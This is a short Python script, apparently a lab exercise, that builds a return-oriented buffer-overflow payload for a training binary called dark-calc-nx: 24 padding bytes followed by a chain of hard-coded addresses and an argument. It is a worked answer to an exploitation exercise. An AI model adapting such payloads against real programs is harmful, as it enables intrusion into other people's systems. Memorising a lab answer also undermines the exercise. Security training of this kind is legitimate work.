#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct

p64 = lambda x: struct.pack("<Q", x)

payload  = b"A" * 24         
payload += p64(0x401a33)     
payload += p64(4)             
payload += p64(0x401a34)      
payload += p64(0x401978)      
payload += p64(0x4016e0)      

sys.stdout.buffer.write(payload)
